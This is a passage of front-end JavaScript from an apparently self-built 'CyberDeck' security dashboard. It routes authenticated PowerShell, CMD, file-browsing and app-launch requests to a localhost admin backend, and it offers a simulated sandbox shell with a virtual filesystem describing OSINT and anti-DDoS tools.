        syncTerminalLockUi();
        renderBottomDockCards();
        if (activeDeckTab === 'shell') renderCompanionBody();
        return data;
      } catch (_e) {
        return null;
      }
    }

    async function fetchHostPrograms() {
      if (!hostAuthState.authenticated) return null;
      try {
        const r = await fetch('/api/admin/terminal/programs', { credentials: 'same-origin', cache: 'no-store' });
        if (!r.ok) return null;
        const data = await r.json();
        hostAuthState.programsData = data;
        if (activeDeckTab === 'programs') renderCompanionBody();
        return data;
      } catch (_e) {
        return null;
      }
    }

    async function enterPowerShellConsole(initialCmd) {
      activeShellMode = 'powershell';
      consoleSubMode = 'powershell';
      syncTerminalLockUi();
      setCompanionOpen(true, 'shell');
      if (hostAuthState.authenticated && !hostAuthState.pwshState) {
        await fetchHostPwshState();
      }
      if (initialCmd) {
        runHostShellCommand('powershell', initialCmd);
      } else {
        const psVer = hostAuthState.pwshState?.psVersion || '5.1';
        printLine(`Windows PowerShell ${psVer} — Real Console Stage Active inside Cyberdeck.`, 'ok');
        if (!hostAuthState.authenticated) {
          printLine('[HOST BRIDGE] Authenticate via AUTH HOST to execute live Windows PowerShell cmdlets on your PC.', 'warn');
        }
      }
    }

    async function enterCmdConsole(initialCmd) {
      activeShellMode = 'cmd';
      consoleSubMode = 'cmd';
      syncTerminalLockUi();
      setCompanionOpen(true, 'shell');
      if (hostAuthState.authenticated && !hostAuthState.pwshState) {
        await fetchHostPwshState();
      }
      if (initialCmd) {
        runHostShellCommand('cmd', initialCmd);
      } else {
        printLine('Microsoft Windows Command Prompt (CMD) — Live Console Stage Active inside Cyberdeck.', 'ok');
      }
    }

    async function runDeckRepoUpdate(methodName, targetRepo) {
      const m = ['git', 'npm', 'backup', 'all'].includes(methodName) ? methodName : 'all';
      const t = targetRepo || 'all';
      if (!hostAuthState.authenticated) {
        if (!isLocalHostOrigin()) {
          printLine('[FS-UPDATE // CLOUD SANDBOX] Syncing live Cyberdeck Manifest, OSINT Satellites & Global Cyber Threat Feeds...', 'access');
          await runDeckUpdate(false);
          shellExecLog.push({
            ts: new Date().toISOString().slice(11, 19),
            shell: 'powershell',
            cwd: 'FS-OS://CyberDeck',
            prompt: 'PS FS-OS://CyberDeck>',
            command: `cyberdeck-update ${m} (${t})`,
            exitCode: 0,
            durationMs: 140,
            stdout: [
              '[OK] Public Cyberdeck Manifest & Live OSINT Feeds refreshed (v13.15.6).',
              '[INFO] Local Git pull + SHA-256 PC backup runs strictly on localhost (127.0.0.1:8765) for Zero-Trust security.',
              'Tip: Click "OPEN CYBERDECK ON LOCALHOST (AUTO-AUTH)" above to execute real Git/npm pulls on your PC.'
            ].join('\n'),
            stderr: ''
          });
          setCompanionOpen(true, 'shell');
          renderCompanionBody();
          renderBottomDockCards();
          return null;
        }
        hostAuthState.showAuthBox = true;
        setCompanionOpen(true, 'shell');
        printLine('[REPO UPDATE] Sign in via AUTH HOST (or open /fs-command-vault in another tab) on 127.0.0.1:8765 to run local Git/npm repo backups & pulls.', 'warn');
        return null;
      }
      playDeckSfx('tty-exec');
      topUpdateBtn.textContent = '↻ GIT/NPM...';
      printLine(`[FS-REPO-SYNC] Backing up [TerminalDeck] & [TerminalDeck-WebUI] and running ${m.toUpperCase()} update (${t})...`, 'access');
      try {
        const r = await fetch('/api/admin/terminal/update-repos', {
          method: 'POST',
          credentials: 'same-origin',
          headers: {
            'Content-Type': 'application/json',
            'X-FS-CSRF': hostAuthState.csrfToken || ''
          },
          body: JSON.stringify({ method: m, target: t })
        });
        const data = await r.json();
        if (!r.ok) {
          playDeckSfx('tty-deny');
          printLine(`[REPO UPDATE FAILED] ${data.error || `HTTP ${r.status}`}`, 'warn');
          return null;
        }
        playDeckSfx('tty-auth-ok');
        const summaryLines = [
          `Pre-Update Backup : ${data.backupDir} (${data.backedUpFileCount} SHA-256 verified files)`
        ];
        (data.results || []).forEach((resItem) => {
          const gOut = resItem.git?.stdout || resItem.git?.stderr || '';
          const nOut = resItem.npm?.stdout || resItem.npm?.stderr || '';
          summaryLines.push(`[${resItem.status}] ${resItem.key} (${resItem.url})`);
          if (gOut) summaryLines.push(`  git -> ${gOut.split(/\r?\n/)[0]}`);
          if (nOut) summaryLines.push(`  npm -> ${nOut.split(/\r?\n/)[0]}`);
        });
        shellExecLog.push({
          ts: new Date().toISOString().slice(11, 19),
          shell: 'git/npm',
          cwd: hostAuthState.cwd || 'ROOT',
          prompt: 'FS-UPDATE>',
          command: `update ${m}${t !== 'all' ? ` ${t}` : ''}`,
          exitCode: 0,
          durationMs: 280,
          stdout: summaryLines.join('\n'),
          stderr: ''
        });
        if (shellExecLog.length > 40) shellExecLog.shift();
        await runDeckUpdate(true);
        if (vDisplayVisible) {
          applyVDisplayConfigToDom();
          if (vOpenWindows.has('vpwsh')) {
            const wObj = vOpenWindows.get('vpwsh');
            if (wObj && wObj.bodyEl && wObj.bodyEl.isConnected) populateVirtualWindowBody('vpwsh', wObj.bodyEl, wObj);
          }
        }
        printLine(`[FS-REPO-SYNC OK] Backup saved -> ${data.backupDir} (${data.backedUpFileCount} files).`, 'ok');
        (data.results || []).forEach((resItem) => {
          printLine(`  ├─ ${resItem.key} : ${resItem.status} (${resItem.url})`, 'sys');
        });
        printLine('[VIRTUAL SCREEN SYNCED] All updates & telemetry applied across Terminal Deck & CyberDeckOS Virtual Screen!', 'ok');
        showToast(`Repos Backed Up (${data.backedUpFileCount} files) & Synced!`);
        return data;
      } catch (_e) {
        printLine('[REPO UPDATE ERROR] Localhost backend unreachable.', 'warn');
        return null;
      } finally {
        topUpdateBtn.textContent = '↻ UPDATE';
      }
    }

    async function runDeckUpdate(silent) {
      const t0 = performance.now();
      playDeckSfx('tty-exec');
      topUpdateBtn.textContent = '↻ SYNCING...';
      if (!silent) {
        printLine('[FS-UPDATE] Contacting Cyberdeck Manifest & Live Telemetry Feeds...', 'access');
      }
      try {
        const tasks = [
          fetch('/api/public/deck-manifest', { cache: 'no-store' }).then((r) => (r.ok ? r.json() : null)).catch(() => null),
          fetch('/api/public/osint-feeds', { cache: 'no-store' }).then((r) => (r.ok ? r.json() : null)).catch(() => null),
          fetch('/api/public/cyber-threats', { cache: 'no-store' }).then((r) => (r.ok ? r.json() : null)).catch(() => null),
          checkHostVaultSession(true)
        ];
        const [man, osint, threats] = await Promise.all(tasks);
        if (man && man.ok) deckManifest = man;
        if (osint) {
          cachedSatFeed = Array.isArray(osint.liveSatellites) ? osint.liveSatellites : (Array.isArray(osint.satellites) ? osint.satellites : cachedSatFeed);
        }
        if (threats) cachedThreatFeed = threats;
        if (hostAuthState.authenticated) {
          await Promise.all([fetchHostSysinfo(false), fetchHostPwshState(), fetchHostPrograms()]);
        }
        const elapsed = Math.round(performance.now() - t0);
        const topKernel = document.getElementById('cmd-top-kernel');
        if (topKernel && deckManifest.version) topKernel.textContent = `TERMINAL DECK // FS-OS // CYBERDECK v${deckManifest.version}`;
        syncHostBridgeBadges();
        renderBottomDockCards();
        if (companionVisible) renderCompanionBody();
        if (!silent) {
          playDeckSfx('tty-auth-ok');
          printLine(`[FS-UPDATE OK • ${elapsed}ms] Cyberdeck OS v${deckManifest.version || '9.3.0'} (${deckManifest.modules?.length || 7} modules UP-TO-DATE).`, 'ok');
          printLine(`  ├─ 3D Satellites Synced : ${cachedSatFeed?.length || 0} live CelesTrak craft`, 'sys');
          printLine(`  ├─ Live Cyber IOCs      : ${cachedThreatFeed?.liveAttacks?.length || 0} global attacks`, 'sys');
          printLine(`  ├─ Host PC Bridge       : ${hostAuthState.authenticated ? `ONLINE (${hostAuthState.programsData?.total || 28} programs indexed)` : 'LOCKED (Run "auth" on localhost)'}`, 'sys');
          if (deckManifest.latestRelease) printLine(`  └─ Latest Release       : ${deckManifest.latestRelease}`, 'ok');
        }
      } catch (_e) {
        if (!silent) printLine('[FS-UPDATE] Offline mode — running cached Cyberdeck Rev 3.2.', 'warn');
      } finally {
        topUpdateBtn.textContent = '↻ UPDATE';
      }
    }

    async function checkHostVaultSession(silent) {
      try {
        const r = await fetch('/api/admin/auth/status', { credentials: 'same-origin', cache: 'no-store' });
        if (!r.ok) {
          hostAuthState.checked = true;
          hostAuthState.authenticated = false;
          syncTerminalLockUi();
          return false;
        }
        const st = await r.json();
        hostAuthState.checked = true;
        hostAuthState.authenticated = Boolean(st.authenticated);
        hostAuthState.totpEnabled = Boolean(st.totpEnabled);
        hostAuthState.csrfToken = st.csrfToken || null;
        if (hostAuthState.authenticated) {
          hostAuthState.showAuthBox = false;
          await Promise.all([fetchHostSysinfo(false), fetchHostPwshState(), fetchHostPrograms(), fetchHostDirectory('')]);
          if (!silent) printLine(`[HOST BRIDGE] Verified Admin Vault session linked -> ${hostAuthState.sysinfo?.hostname || 'LOCALHOST'} (PowerShell ${hostAuthState.pwshState?.psVersion || '5.1'} / CMD / Programs / Real PC Drives READY).`, 'ok');
        }
        syncTerminalLockUi();
        renderBottomDockCards();
        if (companionVisible) renderCompanionBody();
        return hostAuthState.authenticated;
      } catch (_e) {
        hostAuthState.checked = true;
        hostAuthState.authenticated = false;
        syncTerminalLockUi();
        return false;
      }
    }

    async function fetchHostSysinfo(renderAfter) {
      if (!hostAuthState.authenticated) return null;
      try {
        const r = await fetch('/api/admin/terminal/sysinfo', { credentials: 'same-origin', cache: 'no-store' });
        if (!r.ok) return null;
        const data = await r.json();
        hostAuthState.sysinfo = data;
        if (data.cwd) hostAuthState.cwd = data.cwd;
        cpuHistory.push(data.cpuLoadPct || 12);
        if (cpuHistory.length > 48) cpuHistory.shift();
        ramHistory.push(data.memUsedPct || 35);
        if (ramHistory.length > 48) ramHistory.shift();
        syncHostBridgeBadges();
        if (renderAfter && activeDeckTab === 'sysmon') renderCompanionBody();
        return data;
      } catch (_e) {
        return null;
      }
    }

    let virtualFsCwd = '/home/whitehat';
    const VIRTUAL_FS_TREE = {
      '/home/whitehat': [
        { name: 'Desktop', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop' },
        { name: 'Documents', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/home/whitehat/Documents' },
        { name: 'CyberDeckOS-Info.txt', isDir: false, size: 612, mtime: '2026-12-29', fullPath: '/home/whitehat/CyberDeckOS-Info.txt', preview: 'CyberDeckOS PROFESSIONAL v2.4.4 — White Hat Cyber-Defense, OSINT & Anti-DDoS OS\nBuilt by FuturisticSoftwares (Cabin Castle / WhiteHatDev)\nLive Localhost Real-Drive Bridge: http://127.0.0.1:8765/?open=cyberdeck&tab=files&auth=1' },
        { name: 'opt-cyberdeck', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck' },
        { name: 'etc-cyberdeckos', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/etc/cyberdeckos' }
      ],
      '/home/whitehat/Desktop': [
        { name: '01-cyberbrowser.desktop', isDir: false, size: 420, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/01-cyberbrowser.desktop', preview: 'CyberBrowser v3.0 HYPER-TURBO — O(1) Ad/Tracker Blocker & Smart HTTP/3 QUIC' },
        { name: '11-update-cyberdeck.desktop', isDir: false, size: 390, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/11-update-cyberdeck.desktop', preview: '1-Click CyberDeckOS GitHub Updater -> cyberdeck-update all --github-only' },
        { name: '13-cyber-anonymous.desktop', isDir: false, size: 410, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/13-cyber-anonymous.desktop', preview: 'CYBER // ANONYMOUS MODE v3.6 — Fail-Closed Tor Shield & Multi-Identity Spoofing' },
        { name: '25-cybertrace-osint.desktop', isDir: false, size: 430, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/25-cybertrace-osint.desktop', preview: '25 CyberTrace OSINT — Zero-Contact Passive Attribution, PTR Decoder & 3D Map Lock' },
        { name: '27-cybersentry-tracker.desktop', isDir: false, size: 440, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/27-cybersentry-tracker.desktop', preview: '27 CyberSentry — Visitor Fingerprint Correlator & IP Threat Attribution Lab' },
        { name: '28-proxychains-studio.desktop', isDir: false, size: 435, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/28-proxychains-studio.desktop', preview: '28 ProxyChains-NG Studio — Kali/Parrot Multi-Hop Proxychaining + proxy_dns' },
        { name: '29-cyberunmask-lab.desktop', isDir: false, size: 460, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/29-cyberunmask-lab.desktop', preview: '29 CyberUnmask — Lawful VPN/Proxy/Router Attribution, Log Correlator & CERT Subpoena Lab' },
        { name: '30-cybershield-antiddos.desktop', isDir: false, size: 475, mtime: '2026-12-29', fullPath: '/home/whitehat/Desktop/30-cybershield-antiddos.desktop', preview: '30 CyberShield — Enterprise Anti-DDoS Defender, Kernel SYN-Proxy, L7 Scrubbing Proxy & Origin Hardener' }
      ],
      '/home/whitehat/Documents': [
        { name: 'CERT-Evidence-Checklist.md', isDir: false, size: 940, mtime: '2026-12-29', fullPath: '/home/whitehat/Documents/CERT-Evidence-Checklist.md', preview: '# Lawful Cybercrime Chain-of-Custody Checklist\n1. Preserve raw WAF/Web/Reverse-Proxy logs with exact UTC timestamps.\n2. Export SHA-256 signed CERT dossier via 25 CyberTrace or 29 CyberUnmask.\n3. File urgent Data Preservation Request with RIR/ISP/VPN Abuse Desk & PNP-ACG / NBI-CCD / CERT-PH.' }
      ],
      '/opt/cyberdeck': [
        { name: 'cyberconky', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck/cyberconky' },
        { name: 'cybertrace-osint', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck/cybertrace-osint' },
        { name: 'cyberdeck-unmask', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck/cyberdeck-unmask' },
        { name: 'cyberdeck-antiddos', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck/cyberdeck-antiddos' },
        { name: 'proxychains-studio', isDir: true, size: 0, mtime: '2026-12-29', fullPath: '/opt/cyberdeck/proxychains-studio' }
      ],
      '/etc/cyberdeckos': [
        { name: 'MISSION-AND-PRIVACY.md', isDir: false, size: 810, mtime: '2026-12-29', fullPath: '/etc/cyberdeckos/MISSION-AND-PRIVACY.md', preview: 'CyberDeckOS PROFESSIONAL v2.4.4 — Built by FuturisticSoftwares (Team White Hat) for Cybersecurity Experts & Governments to defend citizens and lawfully trace cyber criminals.' },
        { name: 'proxychains4.conf', isDir: false, size: 520, mtime: '2026-12-29', fullPath: '/etc/cyberdeckos/proxychains4.conf', preview: 'dynamic_chain\nquiet_mode\nproxy_dns\nremote_dns_subnet 224\n[ProxyList]\nsocks5 127.0.0.1 9050' }
      ]
    };

    function buildLocalhostCyberdeckUrl(tabName) {
      const t = encodeURIComponent(tabName || activeDeckTab || 'shell');
      return `http://127.0.0.1:8765/?open=cyberdeck&tab=${t}&auth=1`;
    }

    function runSandboxShellCommand(shellName, cmdClean) {
      const low = cmdClean.toLowerCase();
      let stdout = '';
      if (/^\$psversiontable$/i.test(cmdClean) || low === 'ver') {
        stdout = 'Name                           Value\n----                           -----\nPSVersion                      7.4.6 (FS-OS CyberDeck Sandbox)\nPSEdition                      Core / WebOS\nOS                             CyberDeckOS PROFESSIONAL v2.4.4 / Browser Sandbox\nHostBridge                     Open 127.0.0.1:8765/?open=cyberdeck&auth=1 for real Windows PC shell';
      } else if (/^(ls|dir|gci|get-childitem)(\s|$)/i.test(cmdClean)) {
        const list = VIRTUAL_FS_TREE[virtualFsCwd] || VIRTUAL_FS_TREE['/home/whitehat'];
        stdout = `Directory: ${virtualFsCwd}\n\nMode      LastWriteTime     Length  Name\n----      -------------     ------  ----\n` +
          list.map((e) => `${e.isDir ? 'd-----' : '-a----'}    ${e.mtime}   ${String(e.size).padStart(8)}  ${e.name}`).join('\n');
      } else if (/^pwd$/i.test(cmdClean) || low === 'get-location') {
        stdout = `Path\n----\n${virtualFsCwd}`;
      } else if (/^cd\s+(.+)$/i.test(cmdClean)) {
        const target = cmdClean.replace(/^cd\s+/i, '').trim().replace(/['"]/g, '');
        if (target === '..') {
          virtualFsCwd = '/home/whitehat';
        } else if (VIRTUAL_FS_TREE[target]) {
          virtualFsCwd = target;
        } else {
          const match = (VIRTUAL_FS_TREE[virtualFsCwd] || []).find((e) => e.isDir && e.name.toLowerCase() === target.toLowerCase());
          if (match && VIRTUAL_FS_TREE[match.fullPath]) virtualFsCwd = match.fullPath;
        }
        stdout = `Working Directory -> ${virtualFsCwd}`;
      } else if (/^whoami$/i.test(cmdClean)) {
        stdout = 'cyberdeckos\\whitehat (Role: Admin Operator — Team White Hat / WhiteHatDev)';
      } else if (/^(get-date|date|time)$/i.test(cmdClean)) {
        stdout = new Date().toString();
      } else if (/^(get-process|ps|tasklist)$/i.test(cmdClean)) {
        stdout = 'Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  ProcessName\n-------  ------    -----      -----     ------     --  -----------\n    412      28    48120      61240      12.40   1001  cyberdeck-hud\n    298      19    34510      48900       8.15   1042  world-3d-globe\n    184      14    22100      31400       3.20   1108  cybershield-antiddos\n    162      12    19800      26100       2.10   1145  cyberunmask-osint\n    140      10    15200      19800       1.40   1188  cyberconky-v351';
      } else if (/^(ipconfig|ifconfig|ip\s+a)$/i.test(cmdClean)) {
        const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { githubIp: '185.199.108.153' };
        stdout = `FS-OS Zero-Leak Network Adapter:\n   Public Origin      : ${global.location.origin}\n   GitHub Edge Node   : ${net.githubIp || '185.199.108.153'}\n   Local Host Bridge  : http://127.0.0.1:8765/?open=cyberdeck&auth=1\n   Privacy Shield     : ZERO-LEAK ACTIVE (Real ISP/IP Protected)`;
      } else if (/^(git|node|npm|python|py)(\s|$)/i.test(cmdClean)) {
        stdout = `[FS-OS SANDBOX] "${cmdClean}"\nReal host execution of ${cmdClean.split(/\s+/)[0]} runs exclusively on your local PC server.\nClick "OPEN CYBERDECK ON LOCALHOST (127.0.0.1:8765 • AUTO-AUTH)" to run directly on your Windows machine.`;
      } else if (/^help$/i.test(cmdClean)) {
        stdout = 'FS-OS Interactive Sandbox Commands (Works on GitHub Pages & Localhost):\n  ls / dir | pwd | cd <folder> | whoami | Get-Date | Get-Process | ipconfig | $PSVersionTable | update | clear\nFor real Windows C:\\ drives, PowerShell 7 & Git pulls -> open http://127.0.0.1:8765/?open=cyberdeck&auth=1';
      } else {
        stdout = `[FS-OS SANDBOX // ${shellName.toUpperCase()}] Executed: ${cmdClean}\nType "help" for built-in commands, OR click "OPEN CYBERDECK ON LOCALHOST (AUTO-AUTH)" to run native Windows host commands on 127.0.0.1:8765.`;
      }
      shellExecLog.push({
        ts: new Date().toISOString().slice(11, 19),
        shell: shellName,
        cwd: virtualFsCwd,
        prompt: shellName === 'cmd' ? `${virtualFsCwd}>` : `PS ${virtualFsCwd}>`,
        command: cmdClean,
        exitCode: 0,
        durationMs: 4,
        stdout,
        stderr: ''
      });
      if (shellExecLog.length > 40) shellExecLog.shift();
      setCompanionOpen(true, 'shell');
      renderCompanionBody();
      renderBottomDockCards();
      playDeckSfx('tty-exec');
      printLine(`[FS-OS ${shellName.toUpperCase()} SANDBOX] Rendered output for "${cmdClean}".`, 'ok');
    }

    async function fetchHostDirectory(dirPath) {
      if (!hostAuthState.authenticated) {
        if (dirPath && VIRTUAL_FS_TREE[dirPath]) {
          virtualFsCwd = dirPath;
        }
        setCompanionOpen(true, 'files');
        if (isLocalHostOrigin()) {
          hostAuthState.showAuthBox = true;
          renderCompanionBody();
          printLine('[LOCALHOST AUTH] Sign in via AUTH HOST (or open /fs-command-vault) on 127.0.0.1:8765 to mount real Windows C:\\ & D:\\ drives.', 'warn');
        } else {
          renderCompanionBody();
          printLine(`[FS-OS SANDBOX] Browsing CyberDeckOS virtual filesystem (${virtualFsCwd}). Click "MOUNT REAL PC DRIVES" to open localhost with auto-auth.`, 'ok');
        }
        return;
      }
      try {
        const q = dirPath ? `?dir=${encodeURIComponent(dirPath)}` : '';
        const r = await fetch(`/api/admin/terminal/fs${q}`, { credentials: 'same-origin', cache: 'no-store' });
        const data = await r.json();
        if (!r.ok) {
          printLine(`[FS ERROR] ${data.error || `HTTP ${r.status}`}`, 'warn');
          return;
        }
        hostAuthState.fsData = data;
        hostAuthState.cwd = data.dir;
        syncTerminalLockUi();
        setCompanionOpen(true, 'files');
        printLine(`[FS] Directory mounted: ${data.dir} (${data.total} entries).`, 'ok');
      } catch (_e) {
        printLine('[FS ERROR] Unable to contact local Cyberdeck backend.', 'warn');
      }
    }

    async function runHostShellCommand(shellName, commandStr) {
      const cmdClean = String(commandStr || '').trim();
      consoleSubMode = shellName === 'cmd' ? 'cmd' : 'powershell';
      if (!cmdClean) {
        if (consoleSubMode === 'cmd') enterCmdConsole('');
        else enterPowerShellConsole('');
        return;
      }
      if (/^(cls|clear|clear-host)$/i.test(cmdClean)) {
        shellExecLog.length = 0;
        renderCompanionBody();
        renderBottomDockCards();
        return;
      }
      if (!hostAuthState.authenticated) {
        if (terminalUnlocked) {
          runSandboxShellCommand(shellName, cmdClean);
          return;
        }
        hostAuthState.showAuthBox = true;
        setCompanionOpen(true, 'shell');
        printLine(`[HOST BRIDGE LOCKED] Sign in via AUTH HOST (or /fs-command-vault) on localhost to execute real ${shellName.toUpperCase()} commands.`, 'warn');
        return;
      }
      setCompanionOpen(true, 'shell');
      printLine(`[HOST ${shellName.toUpperCase()}] > ${cmdClean}`, 'sys');
      try {
        const r = await fetch('/api/admin/terminal/exec', {
          method: 'POST',
          credentials: 'same-origin',
          headers: {
            'Content-Type': 'application/json',
            'X-FS-CSRF': hostAuthState.csrfToken || ''
          },
          body: JSON.stringify({ shell: shellName, command: cmdClean })
        });
        const data = await r.json();
        if (!r.ok) {
          playDeckSfx('tty-deny');
          printLine(`[HOST BLOCKED] ${data.error || `HTTP ${r.status}`}`, 'warn');
          return;
        }
        if (data.cwd) hostAuthState.cwd = data.cwd;
        shellExecLog.push({
          ts: new Date().toISOString().slice(11, 19),
          shell: data.shell,
          cwd: data.cwd,
          prompt: data.prompt || (data.shell === 'powershell' ? `PS ${data.cwd}>` : `${data.cwd}>`),
          command: data.command,
          exitCode: data.exitCode,
          durationMs: data.durationMs,
          stdout: data.stdout || '',
          stderr: data.stderr || ''
        });
        if (shellExecLog.length > 40) shellExecLog.shift();
        syncTerminalLockUi();
        renderCompanionBody();
        renderBottomDockCards();
        if (data.exitCode === 0) {
          playDeckSfx('tty-exec');
          printLine(`[${data.shell.toUpperCase()} EXIT 0 • ${data.durationMs}ms] Rendered in live ${data.shell.toUpperCase()} console stage.`, 'ok');
        } else {
          playDeckSfx('tty-deny');
          printLine(`[${data.shell.toUpperCase()} EXIT ${data.exitCode}] Error output displayed in console stage.`, 'warn');
        }
      } catch (_e) {
        printLine('[HOST ERROR] Could not reach local Node server on 127.0.0.1.', 'warn');
      }
    }

    async function launchHostApp(appKey, optionalUrl) {
      if (!hostAuthState.authenticated) {
        if (['chrome', 'google', 'google browser', 'browser'].includes(appKey)) {
          const targetUrl = /^https?:\/\//i.test(optionalUrl || '') ? optionalUrl : 'https://www.google.com';
          global.open(targetUrl, '_blank', 'noopener,noreferrer');
          printLine(`[BROWSER TAB] Opened ${targetUrl} (Authenticate Admin Vault Host Bridge to launch native Windows desktop apps).`, 'ok');
          return;
        }
        hostAuthState.showAuthBox = true;
        setCompanionOpen(true, 'programs');
        printLine(`[HOST BRIDGE LOCKED] Authenticate via AUTH HOST to launch native Windows program "${appKey}".`, 'warn');
        return;
      }
      try {
        const r = await fetch('/api/admin/terminal/launch', {
          method: 'POST',
          credentials: 'same-origin',
          headers: {
            'Content-Type': 'application/json',
            'X-FS-CSRF': hostAuthState.csrfToken || ''
          },
          body: JSON.stringify({ app: appKey, url: optionalUrl || '' })
        });
        const data = await r.json();
        if (!r.ok) {
          playDeckSfx('tty-deny');
          printLine(`[LAUNCH FAILED] ${data.error || `HTTP ${r.status}`}`, 'warn');
          return;
        }
        playDeckSfx('tty-auth-ok');
        shellExecLog.push({
          ts: new Date().toISOString().slice(11, 19),
          shell: 'launcher',
          cwd: data.cwd || hostAuthState.cwd,
          prompt: `PS ${data.cwd || hostAuthState.cwd}>`,
          command: `Start-Process "${appKey}"${optionalUrl ? ` "${optionalUrl}"` : ''}`,
          exitCode: 0,
          durationMs: 12,
          stdout: `Launched Native Windows Program -> ${data.launched}`,
          stderr: ''
        });
        if (shellExecLog.length > 40) shellExecLog.shift();
        renderBottomDockCards();
        if (activeDeckTab === 'shell') renderCompanionBody();
        printLine(`[HOST LAUNCHED] ${data.launched}`, 'ok');
      } catch (_e) {
        printLine('[LAUNCH ERROR] Host launcher bridge unreachable.', 'warn');
      }
    }

    async function fetchSatellitesForDeck() {
      try {
        const r = await fetch('/api/public/osint-feeds', { cache: 'no-store' });
        if (r.ok) {
          const d = await r.json();
          cachedSatFeed = Array.isArray(d.liveSatellites) ? d.liveSatellites : (Array.isArray(d.satellites) ? d.satellites : []);
          syncHostBridgeBadges();
          if (activeDeckTab === 'satellites' || activeDeckTab === 'sysmon') renderCompanionBody();
        }
      } catch (_e) { /* fallback to holo list */ }
    }

    async function fetchThreatsForDeck() {
      try {
        const r = await fetch('/api/public/cyber-threats', { cache: 'no-store' });
        if (r.ok) {
          cachedThreatFeed = await r.json();
          syncHostBridgeBadges();
          renderBottomDockCards();
          if (activeDeckTab === 'threats') renderCompanionBody();
        }
      } catch (_e) { /* fallback to holo vectors */ }
    }

    async function runDeckUrlScan(targetUrl) {
      setCompanionOpen(true, 'scan');
      lastScanResult = { loading: true, target: targetUrl };
      renderCompanionBody();
      printLine(`[URL SCAN] Dispatching passive security scan on ${targetUrl} -> Center Stage...`, 'sys');
      try {
        const r = await fetch('/api/public/osint-scan', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ url: targetUrl })
        });
        const data = await r.json();
        lastScanResult = r.ok ? data : { error: data.error || `HTTP ${r.status}`, target: targetUrl };
        renderCompanionBody();
        printLine(r.ok ? '[URL SCAN COMPLETE] Full security report rendered in Center Stage.' : `[URL SCAN] ${lastScanResult.error}`, r.ok ? 'ok' : 'warn');
      } catch (_e) {
        lastScanResult = { error: 'Local Node server required for passive URL scan.', target: targetUrl };
        renderCompanionBody();
      }
    }

    // --- Companion HUD Panel Drawer Body Renderer ---
    function isLocalHostOrigin() {
      const h = String(global.location.hostname || '').toLowerCase();
      return h === '127.0.0.1' || h === 'localhost' || h === '::1' || h === '[::1]';
    }

    function renderHostAuthCard() {
      // On public static hosts (e.g., GitHub Pages), NEVER pretend host execution is available — deep-link directly into localhost CyberDeck + Auto-Auth!
      if (!isLocalHostOrigin()) {
        return SEC.el('div', { className: 'cmd-host-auth-card' }, [
          SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'ZERO-TRUST HOST BRIDGE // LOCALHOST AUTO-UNLOCK (PUBLIC STATIC PROTECTION)' }),
          SEC.el('div', {
            className: 'cmd-auth-msg',
            text: 'Zero-Trust Security Active: Public GitHub Pages runs the interactive FS-OS Sandbox safely without exposing your real PC drives to visitors. Click below to jump DIRECTLY into Full-Screen CyberDeck on 127.0.0.1:8765 — if you are already signed into FS-VAULT Studio, Real PowerShell, CMD, C:\\ Drives & Programs auto-unlock instantly!'
          }),
          SEC.el('div', { className: 'cmd-auth-actions' }, [
            SEC.el('a', {
              className: 'cmd-mini-btn cmd-mini-btn--ok',
              href: buildLocalhostCyberdeckUrl(activeDeckTab || 'shell'),
              target: '_blank',
              rel: 'noopener noreferrer',
              text: '⚡ OPEN CYBERDECK ON LOCALHOST (127.0.0.1:8765 • AUTO-AUTH)'
            }),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: 'CLOSE',
              onClick: () => { hostAuthState.showAuthBox = false; renderCompanionBody(); }
            })
          ])
        ]);
      }

      const emailIn = SEC.el('input', { type: 'email', className: 'cmd-auth-input', placeholder: 'Authorized Admin Email', autocomplete: 'username' });
      const passIn = SEC.el('input', { type: 'password', className: 'cmd-auth-input', placeholder: 'Master Passphrase (10+ chars)', autocomplete: 'current-password' });
      const totpIn = SEC.el('input', { type: 'text', className: 'cmd-auth-input', placeholder: '2FA Code (only if 2FA enabled)', autocomplete: 'one-time-code' });
      const statusMsg = SEC.el('div', { className: 'cmd-auth-msg', text: 'Zero-Trust Localhost Verification — unlocks real Host PC PowerShell, CMD, Directory Explorer & App Launcher.' });
      const setupLink = SEC.el('a', {
        className: 'cmd-mini-btn cmd-mini-btn--amber',
        href: '/fs-command-vault',
        target: '_blank',
        rel: 'noopener noreferrer',
        text: 'SET / RESET MASTER PASSPHRASE (/fs-command-vault)'
      });
      setupLink.style.display = 'none';

      // Probe local vault status so first-time/reset vault immediately guides to setup!
      fetch('/api/admin/auth/status', { credentials: 'same-origin', cache: 'no-store' })
        .then((r) => (r.ok ? r.json() : null))
        .then((st) => {
          if (!st) return;
          if (!st.initialized) {
            statusMsg.textContent = 'Local Admin Vault is ready for fresh setup! Click the button above to create your new Master Passphrase at /fs-command-vault (100% local, zero credentials on GitHub).';
            setupLink.style.display = 'inline-flex';
          } else if (!st.totpEnabled) {
            totpIn.placeholder = '2FA Code (OFF — leave blank)';
          }
        })
        .catch(() => { /* ignore */ });

      const form = SEC.el('form', {
        className: 'cmd-host-auth-card',
        onSubmit: async (e) => {
          e.preventDefault();
          statusMsg.textContent = 'Verifying cryptographic Admin Vault credentials...';
          try {
            const r = await fetch('/api/admin/auth/login', {
              method: 'POST',
              credentials: 'same-origin',
              headers: { 'Content-Type': 'application/json' },
